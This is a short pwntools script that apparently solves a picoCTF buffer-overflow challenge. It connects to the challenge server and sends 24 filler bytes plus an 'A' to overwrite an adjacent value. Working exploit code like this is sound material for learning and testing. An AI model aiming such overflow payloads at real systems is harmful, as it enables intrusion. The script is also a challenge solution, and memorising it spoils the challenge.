from pwn import *

io = remote("saturn.picoctf.net",63525)

payload = b"123456789012345678901234A" # A is 65 or 0x41


io.sendline(payload)
io.interactive()
